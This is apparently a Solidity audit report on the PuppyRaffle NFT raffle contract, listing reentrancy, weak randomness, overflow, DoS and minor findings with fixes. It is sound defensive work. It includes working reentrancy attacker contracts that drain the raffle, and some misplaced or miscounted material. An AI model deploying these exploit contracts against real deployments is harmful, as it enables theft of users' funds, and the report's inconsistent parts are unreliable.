---
title: Protocol Audit Report
author: Reynald Olinga
date: November 12, 2025
header-includes:
  - \usepackage{titling}
  - \usepackage{graphicx}
---

\begin{titlepage}
    \centering
    \begin{figure}[h]
        \centering
        \includegraphics[width=0.5\textwidth]{logo.pdf} 
    \end{figure}
    \vspace*{2cm}
    {\Huge\bfseries PuppyRaffle Audit Report\par}
    \vspace{1cm}
    {\Large Version 1.0\par}
    \vspace{2cm}
    {\Large\itshape Reynald\_Olinga\par}
    \vfill
    {\large \today\par}
\end{titlepage}

\maketitle

<!-- Your report starts here! -->

Prepared by: [Reynald Olinga](https://cyfrin.io)
Lead Security Researcher: 
- Reynald Olinga

# Table of Contents
- [Table of Contents](#table-of-contents)
- [Protocol Summary](#protocol-summary)
- [Disclaimer](#disclaimer)
- [Risk Classification](#risk-classification)
- [Audit Details](#audit-details)
  - [Scope](#scope)
  - [Roles](#roles)
- [Executive Summary](#executive-summary)
  - [Issues found](#issues-found)
- [Findings](#findings)
  - [High](#high)
    - [\[H-1\] The refund of the the ticket via the `PuppyRaffle::refund` function can be vulnerable to Reentrancy attack and a malicious person can drain all the money of the balance](#h-1-the-refund-of-the-the-ticket-via-the-puppyrafflerefund-function-can-be-vulnerable-to-reentrancy-attack-and-a-malicious-person-can-drain-all-the-money-of-the-balance)
    - [\[H-2\] There is weakness of randomness inside the `PuppyRaffle::selectWinner` function `block.timestamp` `players.length` `block.difficulty` variable are very manipulable and that can distort the randomness of the raffle. They allow the users to influence or predict the winning puppy or the raffle](#h-2-there-is-weakness-of-randomness-inside-the-puppyraffleselectwinner-function-blocktimestamp-playerslength-blockdifficulty-variable-are-very-manipulable-and-that-can-distort-the-randomness-of-the-raffle-they-allow-the-users-to-influence-or-predict-the-winning-puppy-or-the-raffle)
    - [\[H-3\] There is an integer overflow issue in the `PuppyRaffle::selectWinner` that can totally distort the `totalFees` amount](#h-3-there-is-an-integer-overflow-issue-in-the-puppyraffleselectwinner-that-can-totally-distort-the-totalfees-amount)
    - [\[H-4\] Smart contract wallets raffle winners without a `receive` or a fallback function will block the start of a new contest](#h-4-smart-contract-wallets-raffle-winners-without-a-receive-or-a-fallback-function-will-block-the-start-of-a-new-contest)
  - [Medium](#medium)
    - [\[M-1\]  Looping through players array to check duplicates `PuppyRaffle::enterRaffle` is a potential DoS attack, incrementing gas cost for future entrance](#m-1--looping-through-players-array-to-check-duplicates-puppyraffleenterraffle-is-a-potential-dos-attack-incrementing-gas-cost-for-future-entrance)
    - [\[M-2\] Casting a uint variable can be tricky sometimes in the `PuppyRaffle::selectWinner` function we are casting the `totalFees` amount without verification that is an unsafe casting](#m-2-casting-a-uint-variable-can-be-tricky-sometimes-in-the-puppyraffleselectwinner-function-we-are-casting-the-totalfees-amount-without-verification-that-is-an-unsafe-casting)
  - [Low](#low)
    - [\[L-1\] `PuppyRaffle::getActivePlayerIndex` returns 0 for a non existent players and for players at index 0, causing a player at index 0 to incorrectly think they have not entered the raffle](#l-1-puppyrafflegetactiveplayerindex-returns-0-for-a-non-existent-players-and-for-players-at-index-0-causing-a-player-at-index-0-to-incorrectly-think-they-have-not-entered-the-raffle)
  - [Gas](#gas)
    - [\[G-1\]  Unchange state variable should be declared constant or immutable](#g-1--unchange-state-variable-should-be-declared-constant-or-immutable)
    - [\[G-2\] Storage variable in a loop should be cached](#g-2-storage-variable-in-a-loop-should-be-cached)
  - [Informational](#informational)
    - [\[I-1\]  Unspecific Solidity Pragma](#i-1--unspecific-solidity-pragma)
    - [\[I-2\] Using an Outdated Version of Solidity is Not Recommended](#i-2-using-an-outdated-version-of-solidity-is-not-recommended)
    - [\[I-3\]: Address State Variable Set Without Checks](#i-3-address-state-variable-set-without-checks)
    - [\[I-4\] `PuppyRaffle::selectWinner` does not follow CEI, which is not the best practice](#i-4-puppyraffleselectwinner-does-not-follow-cei-which-is-not-the-best-practice)
    - [\[I-5\] There is weakness of randomness inside the `PuppyRaffle::selectWinner` function `block.difficulty` variable  can be  manipulate and that can distort the randomness of the rarity  of tokens.](#i-5-there-is-weakness-of-randomness-inside-the-puppyraffleselectwinner-function-blockdifficulty-variable--can-be--manipulate-and-that-can-distort-the-randomness-of-the-rarity--of-tokens)
    - [\[I-6\] Ue of magic numbers is discouraged](#i-6-ue-of-magic-numbers-is-discouraged)
    - [\[I-7\] State Changes are Missing Events](#i-7-state-changes-are-missing-events)
    - [\[I-8\] \_isActivePlayer is never used and should be removed](#i-8-_isactiveplayer-is-never-used-and-should-be-removed)

# Protocol Summary


This project is to enter a raffle to win a cute dog NFT. The protocol should do the following:

1. Call the `enterRaffle` function with the following parameters:
   1. `address[] participants`: A list of addresses that enter. You can use this to enter yourself multiple times, or yourself and a group of your friends.
2. Duplicate addresses are not allowed
3. Users are allowed to get a refund of their ticket & `value` if they call the `refund` function
4. Every X seconds, the raffle will be able to draw a winner and be minted a random puppy
5. The owner of the protocol will set a feeAddress to take a cut of the `value`, and the rest of the funds will be sent to the winner of the puppy.

# Disclaimer

The Reynald Olinga team makes all effort to find as many vulnerabilities in the code in the given time period, but holds no responsibilities for the findings provided in this document. A security audit by the team is not an endorsement of the underlying business or product. The audit was time-boxed and the review of the code was solely on the security aspects of the Solidity implementation of the contracts.

# Risk Classification

|            |        | Impact |        |     |
| ---------- | ------ | ------ | ------ | --- |
|            |        | High   | Medium | Low |
|            | High   | H      | H/M    | M   |
| Likelihood | Medium | H/M    | M      | M/L |
|            | Low    | M      | M/L    | L   |

We use the [CodeHawks](https://docs.codehawks.com/hawks-auditors/how-to-evaluate-a-finding-severity) severity matrix to determine severity. See the documentation for more details.

# Audit Details 

- Commit Hash: 2a47715b30cf11ca82db148704e67652ad679cd8
- In Scope:

## Scope 

```
./src/
#-- PuppyRaffle.sol
```

## Roles

Owner - Deployer of the protocol, has the power to change the wallet address to which fees are sent through the `changeFeeAddress` function.
Player - Participant of the raffle, has the power to enter the raffle with the `enterRaffle` function and refund value through `refund` function.

# Executive Summary

This security assessment was conducted on the Puppy Raffle smart contract protocol, a decentralized application designed to allow users to enter a raffle for the chance to win a randomly minted puppy NFT. Participants enter the raffle by submitting one or more addresses, with each valid entry representing a ticket. At predefined time intervals, the protocol selects a winner, mints a puppy NFT, distributes the raffle proceeds, and allows non-winning participants to claim refunds prior to the draw. A protocol-defined fee is taken by the owner, with the remaining funds awarded to the winner.

The objective of this audit was to evaluate the protocol’s security, correctness, and robustness, with a specific focus on participant management, Ether handling, access control, randomness assumptions, and fund distribution logic.

The findings outlined in this report are accompanied by practical remediation recommendations aligned with industry best practices. Implementing these recommendations will significantly improve the protocol’s safety, reliability, and trustworthiness prior to deployment in a production environment.

## Issues found

| Severity | Number of issues found |
| -------- | ---------------------- |
| High     | 4                      |
| Medium   | 2                      |
| Low      | 1                      |
| Info     | 8                      |
| Gas      | 1                      |
| Total    | 16                     |

# Findings

## High

### [H-1] The refund of the the ticket via the `PuppyRaffle::refund` function can be vulnerable to Reentrancy attack and a malicious person can drain all the money of the balance


**Description:**

The `PuppyRaffle::refund` allow us to refund the cost of the ticket of any player who want to leave the raffle. But there is a vulnerability in the refund process. Indeed an attacker can drain our money with an reentrancy attack because the function does not follow the CEI . The `PuppyRaffle::refund` function make an external call to the `msg.sender` address and only after making that external call we update the `PuppyRaffle::players` array.

```javascript

/// @param playerIndex the index of the player to refund. You can find it externally by calling `getActivePlayerIndex`
    /// @dev This function will allow there to be blank spots in the array
    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(
            playerAddress == msg.sender,
            "PuppyRaffle: Only the player can refund"
        );
        require(
            playerAddress != address(0),
            "PuppyRaffle: Player already refunded, or is not active"
        );

         // @audit Potential reentrancy issue here, consider using a reentrancy guard
     @>   payable(msg.sender).sendValue(entranceFee);

     @>   players[playerIndex] = address(0);
        emit RaffleRefunded(playerAddress);
    }

```
A player who has entered the raffle could have a `fallback / receive` function that call the `PuppyRaffle::refund` function again and claim another refund. They could continue the cycle till the contract balance is drained. 

**Impact**

All the money of the raffle  can be stole with an reentrancy attack wich can happen when we sen eth to an external contract without an update of ou state. That allows the participants to call a recieve function which would drained our contract. 

**Proof of Concept:**
​
1. User enters the raffle
2. Attacker sets up a contract with a `fallback` function that calls `PuppyRaffle::refund`
3. Attacker enters the raffle
4. Attacker calls `PuppyRaffle::refund` from their attack contract, draining the PuppyRaffle balance.
​

<summary>PoC Code</summary>
​
Add the following to `PuppyRaffle.t.sol`

```javascript

​
// test to confirm vulnerability
function testCanGetRefundReentrancy() public {
    address[] memory players = new address[](4);
    players[0] = playerOne;
    players[1] = playerTwo;
    players[2] = playerThree;
    players[3] = playerFour;
    puppyRaffle.enterRaffle{value: entranceFee * 4}(players);
​
    ReentrancyAttacker attackerContract = new ReentrancyAttacker(puppyRaffle);
    address attacker = makeAddr("attacker");
    vm.deal(attacker, 1 ether);
​
    uint256 startingAttackContractBalance = address(attackerContract).balance;
    uint256 startingPuppyRaffleBalance = address(puppyRaffle).balance;
​
    // attack
​
    vm.prank(attacker);
    attackerContract.attack{value: entranceFee}();
​
    // impact
    console.log("attackerContract balance: ", startingAttackContractBalance);
    console.log("puppyRaffle balance: ", startingPuppyRaffleBalance);
    console.log("ending attackerContract balance: ", address(attackerContract).balance);
    console.log("ending puppyRaffle balance: ", address(puppyRaffle).balance);
}
```

And this contract as well 
```javascript

contract ReentrancyAttacker {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee;
    uint256 attackerIndex;
​
    constructor(PuppyRaffle _puppyRaffle) {
        puppyRaffle = _puppyRaffle;
        entranceFee = puppyRaffle.entranceFee();
    }
​
    function attack() public payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        attackerIndex = puppyRaffle.getActivePlayerIndex(address(this));
        puppyRaffle.refund(attackerIndex);
    }
​
    function _stealMoney() internal {
        if (address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackerIndex);
        }
    }
​
    fallback() external payable {
        _stealMoney();
    }
​
    receive() external payable {
        _stealMoney();
    }
}
```


**Recommanded Mitigation**

1. First  of all to counter this attack we can make our function `PuppyRaffle::refund` follow the CEI patern 
- Checks
- Effects
- Interactions

1. Secondly we can make our contract unvulnerable to reentrancy attack by using the `openzeppelin's` modifier (`ReentrancyGuard`)
2. Otherwise we can use a locker to lock our function : 

Also to prevent this, we should have the `PuppyRaffle::refund` function update the `players` array before making the external call. Additionally we should move the event emission up as well.
​
```diff
function refund(uint256 playerIndex) public {
    address playerAddress = players[playerIndex];
    require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
    require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");
+   players[playerIndex] = address(0);
+   emit RaffleRefunded(playerAddress);
    payable(msg.sender).sendValue(entranceFees);
-   players[playerIndex] = address(0);
-   emit RaffleRefunded(playerAddress);
}
```


### [H-2] There is weakness of randomness inside the `PuppyRaffle::selectWinner` function `block.timestamp` `players.length` `block.difficulty` variable are very manipulable and that can distort the randomness of the raffle. They allow the users to influence or predict the winning puppy or the raffle 

**Description**

In the `PuppyRaffle::selectWinner` function we should randomly choose the `winnerIndex` from which the winner of the raffle will come from. To choose that `winnerIndex` we use the following code : 

```javascript
    uint256 winnerIndex = uint256(
                keccak256(
                    abi.encodePacked(msg.sender, block.timestamp, block.difficulty)
                )
            ) % players.length;

```
This randomness is based on three variables `msg.sender, block.timestamp, block.difficulty` a player wanting to win a all cost can manipulate those variables and predict the winner of the raffle. 

*Note:* This additionally means users could front-run this function and call `refund` if they see they are not the winner. 

**Impact**

The `block.timestamp`, the `block.difficulty` and the `players.length`  can be influenced by users to some extent so they should be avoided; If a player know that he will not win the raffle he can ask for a refund and leave the raffle or he can manipulate those "random values" to be the winner of the raffle.They can also selected the `rarest` puppy. making the entire raffle wothless if it becomes a gas war as to who wins the raffle.

**Proof of concept**

1. Validators can know the values of `block.timestamp` and `block.difficulty` ahead of time and usee that to predict when/how to participate. See the [solidity blog on prevrandao](https://soliditydeveloper.com/prevrandao). `block.difficulty` was recently replaced with prevrandao.
2. User can mine/manipulate their `msg.sender` value to result in their address being used to generate the winner!
3. Users can revert their `selectWinner` transaction if they don't like the winner or resulting puppy.
​
Using on-chain values as a randomness seed is a [well-documented attack vector](https://betterprogramming.pub/how-to-generate-truly-random-numbers-in-solidity-and-blockchain-9ced6472dbdf) in the blockchain space.




**Recommandation**

We should not use `block.timestamp` or `players.length` because they can be manipulated or influenced by the miners or by the players. 
Otherwise we can use `Chainlink VRF` to set the randomness of the raffle 


### [H-3] There is an integer overflow issue in the `PuppyRaffle::selectWinner` that can totally distort the `totalFees` amount 

**Description**

In the `PuppyRaffle::selectWinner`  the total of fees that the owner of the contract should be able to collect is : 
```javascript
totalFees = totalFees + uint64(fee);
```
but `totalFees` is a uint64 type the maximum number of a uint64 is ... if we add the `uint64(fee)` to that amount that wil exceded the uint64 maximum amout and the count will restart to 0 

**Impact** 

If we do not fix that issue there will be some problem with the amout: `totalFees`, that the owner is suppose to withdraw and that can totally distort that amount in some case the owner will not get the amount that he is suppose to get leaving the fees permanently stuck in the contract.

**Proof of concept**

If the  amount of the `totalFees` exceded the maximum of uint64 the fees that the owner should be able to collect will be distort 

1. We conclude a raffle of 4 players
2. We then have 89 players enter a new raffle, and conclude the raffle
3. totalFees will be:


```javascript
totalFees = totalFees + uint64(fee);
// substituted
totalFees = 800000000000000000 + 17800000000000000000;
// due to overflow, the following is now the case
totalFees = 153255926290448384;

```
1. You will not be able to withdraw due to the line in `PuppyRaffle::withdrawFees`

```javascript

require(address(this).balance ==
uint256(totalFees), "PuppyRaffle: There are currently players active!");
```

**Recommended Mitigation**

There is many ways to fix this issue: 
- We can use a recent version of solidity
- We can use bigger uints 
- We can verify the highest number of the uint and see if the protocol can pass the number 

There are also few recommended mitigations like:
​
1. Use a newer version of Solidity that does not allow integer overflows by default.

```diff
- pragma solidity ^0.7.6;
+ pragma solidity ^0.8.18;
```
Alternatively, if you want to use an older version of Solidity, you can use a library like OpenZeppelin's `SafeMath` to prevent integer overflows.
​
1. Use a `uint256` instead of a `uint64` for `totalFees`.

```diff
- uint64 public totalFees = 0;
+ uint256 public totalFees = 0;
```
2. Remove the balance check in `PuppyRaffle::withdrawFees`

```diff
- require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
```
We additionally want to bring your attention to another attack vector as a result of this line in a future finding.

### [H-4] Smart contract wallets raffle winners without a `receive` or a fallback function will block the start of a new contest 

**Description:**

The `PuppyRaffle::selectWinner` function is responsible for resetting the lottery. However, if the winner is a smart contract wallet that rejects payment, the lottery would not be able to restart.
​
Non-smart contract wallet users could reenter, but it might cost them a lot of gas due to the duplicate check.
​
**Impact:** 

The `PuppyRaffle::selectWinner` function could revert many times, and make it very difficult to reset the lottery, preventing a new one from starting.
​
Also, true winners would not be able to get paid out, and someone else would win their money!
​
**Proof of Concept:**

1. 10 smart contract wallets enter the lottery without a fallback or receive function.
2. The lottery ends
3. The `selectWinner` function wouldn't work, even though the lottery is over!
​
**Recommended Mitigation:** 

There are a few options to mitigate this issue.
​
1. Do not allow smart contract wallet entrants (not recommended)
2. Create a mapping of addresses -> payout so winners can pull their funds out themselves, putting the owners on the winner to claim their prize. (Recommended) 


```javascript

//@audit Potential reentrancy issue here, consider using a reentrancy guard
        (bool success, ) = winner.call{value: prizePool}("");
        require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
```

<summary>PoC</summary>

```javascript

contract Attacker {
    Vulnerable victim;

    constructor(address _victim) {
        victim = Vulnerable(_victim);
    }

    fallback() external payable {
        if(address(victim).balance > 0) {
            victim.withdraw();
        }
    }

    function attack() external payable {
        victim.deposit{value: msg.value}();
        victim.withdraw();
    }
}

```


**Recommanded Mitigation**

1. First  of all to counter this attack we can make our function `PuppyRaffle::refund` follow the CEI patern 
- Checks
- Effects
- Interactions

1. Secondly we can make our contract unvulnerable to reentrancy attack by using the `openzeppelin's` modifier (`ReentrancyGuard`)
2. Otherwise we can use a locker to lock our function : 


## Medium

### [M-1]  Looping through players array to check duplicates `PuppyRaffle::enterRaffle` is a potential DoS attack, incrementing gas cost for future entrance 


**Description:**
The `PuppyRaffle::enterRaffle` function loops through the `PuppyRaffle::players` array to store all the players and verify that there is no duplication of players. However the longer that array is the more checks a new player will have to make. This means that the gas cost for players who enter righ when the raffle start will be dramatically low compare to the gas cost for the players who enter the raffle after that. Every new players in the `players` array is an additionnal check the loop will make. 

```javascript 
// @audit DoS attack
for (uint256 i = 0; i < players.length - 1; i++) {
            for (uint256 j = i + 1; j < players.length; j++) {
                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
```

**Impact:**
The more the players entered the raffle the more the entranceFee is bigger and that cause a huge disavantages for players that entered the raffle late. In the long term it will be impossible to pay the `PuppyRaffle__entranceFee` for the players. A malicious user can enter the raffle with multiple address to block the contract. 

**Proof of code:**
If we have 2 set of 100 players enter, the gas costs will be as such: 
- 1st 100 players : ~6252048 gas 
- 2nd 100 players : ~18068138 gas 

This is more than 3* expensive for the second 100 players 

<summary>PoC</summary>
Place the following test into `PuppyRaffle.t.sol`.

```javascript

function test_denialOfService() public {
        //     address[] memory players = new address[](1);
        //     players[0] = playerOne;
        //     puppyRaffle.enterRaffle{value: entranceFee}(players);
        //     assertEq(puppyRaffle.players(0), playerOne);

        ///// For the first hundred

        vm.txGasPrice(1);

        uint256 playersNum = 100;
        address[] memory players = new address[](playersNum);
        for (uint256 i = 0; i < playersNum; i++) {
            players[i] = address(i);
        }

        uint256 gasStart = gasleft();
        puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players);
        uint256 gasEnd = gasleft();
        uint256 gasUsedFirst = (gasStart - gasEnd) * tx.gasprice;

        ///// For the second hundred

        address[] memory playersTwo = new address[](playersNum);
        for (uint256 i = 0; i < playersNum; i++) {
            playersTwo[i] = address(i + playersNum);
        }

        uint256 gasStartSecond = gasleft();
        puppyRaffle.enterRaffle{value: entranceFee * playersNum}(playersTwo);
        uint256 gasEndSecond = gasleft();
        uint256 gasUsedSecond = (gasStartSecond - gasEndSecond) * tx.gasprice;

        assert(gasUsedSecond > gasUsedFirst);
    }

```

**Recommended Mitigation:**  

There a few recommandations 

1. Consider allowing a duplicates. Users can make new wallet addresses anyways, so a duplicate check doesn't prevent the same person to enter the raflle just the same wallet address
2. Consider using a mapping to check for duplicates. This would allow constant time lookup of whether a user has already entered

```diff
 
+    mapping(address => uint256) public addressToRaffleId;
+    uint256 public raffleId = 0;
    .
    .
    .
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
        for (uint256 i = 0; i < newPlayers.length; i++) {
            players.push(newPlayers[i]);
+            addressToRaffleId[newPlayers[i]] = raffleId;
        }
​
-        // Check for duplicates
+       // Check for duplicates only from the new players
+       for (uint256 i = 0; i < newPlayers.length; i++) {
+          require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Duplicate player");
+       }
-        for (uint256 i = 0; i < players.length; i++) {
-            for (uint256 j = i + 1; j < players.length; j++) {
-                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
-            }
-        }
        emit RaffleEnter(newPlayers);
    }
.
.
.
    function selectWinner() external {
+       raffleId = raffleId + 1;
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");

```
3. Alternatively, you could use [OpenZeppelin's `EnumerableSet` library].




### [M-2] Casting a uint variable can be tricky sometimes in the `PuppyRaffle::selectWinner` function we are casting the `totalFees` amount without verification that is an unsafe casting

**Description** 

In the `PuppyRaffle::selectWinner` function we are casting the `totalFees` in a `uint64` variable. The maximum value of the uint64 variable is `18446744073709551615` wich represent 18 ETH. However if the totalFees amount is 20 ETH the uint64 value of that amount will be `1.553255926290448384` that means that the owner of the contract will only collect 1.5 ETH istead of 20 ETH.

**Impact**

When the totalFees amount exceeds  the maximum of uint64 the amount that the owner should collect will be distord because when we get over `18446744073709551615` the count restart to 0 and the first 18 ETH are lost. 

**Proof of Code**

```javascript

reynald@reynald-Inspiron-7537:~/Documents/programation/Blockchain/Security reseacher/Puppy_raffle Audit /4-puppy-raffle-audit$ chisel
Welcome to Chisel! Type `!help` to show available commands.
➜ uint64 my64Uint = type(uint64).max;
➜ uint256 twentyEth = 20e18;
➜ my64Uint = uint64(twentyEth)
Type: uint64
 Hex: 0x
 Hex (full word): 0x000000000000000000000000000000000000000000000000158e460913d00000
 Decimal: 1553255926290448384
➜ 
```

**Recommandation Mitigation** 

To avoid that error we can use a higher type of uint or we can fix a limit for the amount to collect but that is not a great option. Otherwise we can use a recent version of solidity to avoid the overflow. 

## Low

### [L-1] `PuppyRaffle::getActivePlayerIndex` returns 0 for a non existent players and for players at index 0, causing a player at index 0 to incorrectly think they have not entered the raffle 

**Description**

If a player is in the `PuppyRaffle::players` array at index 0, this will return 0, but according to the natspec, it will also return 0 if the player is not in the array. 

```javascript

function getActivePlayerIndex(
        address player
    ) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
                return i;
            }
        }
        // q what if player is at index 0 ?
        // @audit if the player is at index 0 it will return 0 and the player might think there are not active !
        return 0;
    }
```
**Impact**

 A player at index 0 to incorrectly think they have not entered the raffle and attempt to enter the raffle again  wasting gas 

**Proof of concept**

1. User enter the raffle they are the first entrant 
2. `PuppyRaffle::getActivePlayerIndex` return 0
3. User thinks they have not correctly entered the raffle due to the function documentation. 

**Recommended Mitigation** 

The easiest recommandation would be to revert if the player is not in the array instead of returning 0  
You could also reserve the 0th position for any competition. But a better solution will be to return a `int256` where the function returns -1 if the player is not active 

## Gas

### [G-1]  Unchange state variable should be declared constant or immutable 

Reading from storage is most expensive than read from constant or immutable 

Instances: 
- `Puppyraffle::raffleDuration` should be `immutable`
- `Puppyraffle::commonImageUri` should be `constant`
- `Puppyraffle::rareImageUri` should be `constant`
- `Puppyraffle::legendaryImageUri` should be `constant`

### [G-2] Storage variable in a loop should be cached 

Everytime you call `players.length` you read from storage as opposed to memory wich is more gas efficient 

```diff

+    uint256 playersLength = players.length
-   for (uint256 i = 0; i < players.length - 1; i++) {
+  for (uint256 i = 0; i < playersLength - 1; i++) 
-                for (uint256 j = i + 1; j < players.length; j++) {
+   for(uint256 j = i + 1;  j < playersLength; j++)
                    require(
                        players[i] != players[j],
                        "PuppyRaffle: Duplicate player"
                    );
                }
            }
```

## Informational

### [I-1]  Unspecific Solidity Pragma

Consider using a specific version of Solidity in your contracts instead of a wide version. For example, instead of `pragma solidity ^0.8.0;`, use `pragma solidity 0.8.0;`

<summary>1 Found Instances</summary>

- Found in src/PuppyRaffle.sol [Line: 2](src/PuppyRaffle.sol)

  ```solidity
  pragma solidity ^0.7.6;
  ```


### [I-2] Using an Outdated Version of Solidity is Not Recommended
​
solc frequently releases new compiler versions. Using an old version prevents access to new Solidity security checks. We also recommend avoiding complex pragma statement.
Recommendation
​
**Recommendations:**
​
Deploy with any of the following Solidity versions:
​
    0.8.18
​
The recommendations take into account:
​
    Risks related to recent releases
    Risks of complex code generation changes
    Risks of new language features
    Risks of known bugs
​
Use a simple pragma version that allows any of these versions. Consider using the latest version of Solidity for testing.


### [I-3]: Address State Variable Set Without Checks

Check for `address(0)` when assigning values to address state variables.

<summary>2 Found Instances</summary>


- Found in src/PuppyRaffle.sol [Line: 75](src/PuppyRaffle.sol#L75)

```solidity
        feeAddress = _feeAddress;
```

- Found in src/PuppyRaffle.sol [Line: 249](src/PuppyRaffle.sol#L249)

  ```solidity
          feeAddress = newFeeAddress;
  ```


### [I-4] `PuppyRaffle::selectWinner` does not follow CEI, which is not the best practice

It is bes to keep code clean 

```diff
-   (bool success,) = winner.call{value: prizePool}("");
-   require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
+   (bool success,) = winner.call{value: prizePool}("");
+   require(success, "PuppyRaffle: Failed to send prize pool to winner");
    
```

### [I-5] There is weakness of randomness inside the `PuppyRaffle::selectWinner` function `block.difficulty` variable  can be  manipulate and that can distort the randomness of the rarity  of tokens.

**Description**

In the `PuppyRaffle::selectWinner` function we should randomly choose the `rarity` of tpkens which the winner of the raffle will  win. To choose that `rarity` we use the following code : 
```javascript
    uint256 rarity = uint256(
            keccak256(abi.encodePacked(msg.sender, block.difficulty))
        ) % 100;
        if (rarity <= COMMON_RARITY) {
            tokenIdToRarity[tokenId] = COMMON_RARITY;
        } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
            tokenIdToRarity[tokenId] = RARE_RARITY;
        } else {
            tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
        }

```
This randomness is based on two variables `msg.sender,  block.difficulty` a minter can easily  manipulate those variables and make a winner win some rare tokens. 

**Impact**

When a player win the raffle the rarity of token that he wins can be manipulate by miners 

**Proof of code**

**Recommandation**

We should not use `block.timestamp` or `players.length` because they can be manipulated or influenced by the miners or by the players. 
Otherwise we can use `Chainlink VRF` to set the randomness of the raffle 

### [I-6] Ue of magic numbers is discouraged 

It can be confusing to see number literals in a codebase, and it's much more readable if the numbers are given a name.
​
Examples:
   
    ```js
    uint256 public constant PRIZE_POOL_PERCENTAGE = 80;
    uint256 public constant FEE_PERCENTAGE = 20;
    uint256 public constant POOL_PRECISION = 100;
​
    uint256 prizePool = (totalAmountCollected * PRIZE_POOL_PERCENTAGE) / POOL_PRECISION;
    uint256 fee = (totalAmountCollected * FEE_PERCENTAGE) / POOL_PRECISION;
    ```

### [I-7] State Changes are Missing Events
​
A lack of emitted events can often lead to difficulty of external or front-end systems to accurately track changes within a protocol.
​
It is best practice to emit an event whenever an action results in a state change.
​
Examples:
- `PuppyRaffle::totalFees` within the `selectWinner` function
- `PuppyRaffle::raffleStartTime` within the `selectWinner` function
- `PuppyRaffle::totalFees` within the `withdrawFees` function

### [I-8] _isActivePlayer is never used and should be removed
​
**Description:** 

The function PuppyRaffle::_isActivePlayer is never used and should be removed.
​
```diff
-    function _isActivePlayer() internal view returns (bool) {
-        for (uint256 i = 0; i < players.length; i++) {
-            if (players[i] == msg.sender) {
-                return true;
-            }
-        }
-        return false;
-    }
```
